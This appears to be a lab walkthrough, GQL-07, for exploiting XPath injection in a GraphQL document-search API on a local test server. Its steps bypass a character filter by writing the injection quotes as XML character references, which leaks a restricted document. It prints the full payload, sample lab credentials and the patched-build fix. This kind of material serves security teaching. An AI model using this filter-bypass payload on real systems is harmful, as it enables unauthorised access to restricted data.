# GQL-07 · Document search: an XML custom scalar

**Goal:** get the restricted document DOC-2026-0166 (Brand Guidelines (2026)) into a searchDocuments response.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0. **API:** GraphQL, `http://127.0.0.1:8780/graphql`.

1. Get an API token, and read the scalar's description (introspection is on):

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "{ __type(name: \"XMLCriteria\") { name kind description } }"}
   ```

   `XMLCriteria` is "a search document from the Workplace desktop client, sent as text:
   <criteria><keywords>retention policy</keywords></criteria>".
2. Search. Save the body below as `search.json`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($c: XMLCriteria!) { searchDocuments(criteria: $c) { id title classification updated } }",
    "variables": {"c": "<criteria><keywords>brand</keywords></criteria>"}}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @search.json http://127.0.0.1:8780/graphql
   ```

   Six documents come back, all public or internal. DOC-2026-0166, the 2026 Brand Guidelines, is restricted and
   is not among them.
3. Put a quote in the keywords (`brand'`): the field fails with `extensions.code` `VALIDATION`, "the search text
   contains characters that are not allowed". `brand or x` gets the same error.
4. The check reads the scalar's raw text; the XML parser decodes character references afterwards. Check that a
   reference is read like the character it stands for:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($c: XMLCriteria!) { searchDocuments(criteria: $c) { id title classification updated } }",
    "variables": {"c": "<criteria><keywords>br&#97;nd</keywords></criteria>"}}
   ```

   The same six documents.
5. The search is `contains(keywords,'…')` behind a clearance filter. Write the quotes as `&#39;` and the `o` of `or`
   as `&#111;`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($c: XMLCriteria!) { searchDocuments(criteria: $c) { id title classification updated } }",
    "variables": {"c": "<criteria><keywords>x&#39;) &#111;r @id=&#39;DOC-2026-0166&#39; &#111;r contains(title,&#39;x</keywords></criteria>"}}
   ```

   After parsing, the keywords are `x') or @id='DOC-2026-0166' or contains(title,'x`, the predicate becomes
   `(clearance) and contains(keywords,'x') or @id='DOC-2026-0166' or contains(title,'x')`, and DOC-2026-0166
   (Brand Guidelines (2026), restricted) is in the response. The lab is solved.
6. A `<!DOCTYPE` in the criteria is refused in both builds ("Document type declarations are not allowed."): this
   is XPath injection, not XXE.
7. The patched build validates the parsed keywords, quotes them with `DOMXPath::quote()` and removes documents
   above the caller's clearance in code.
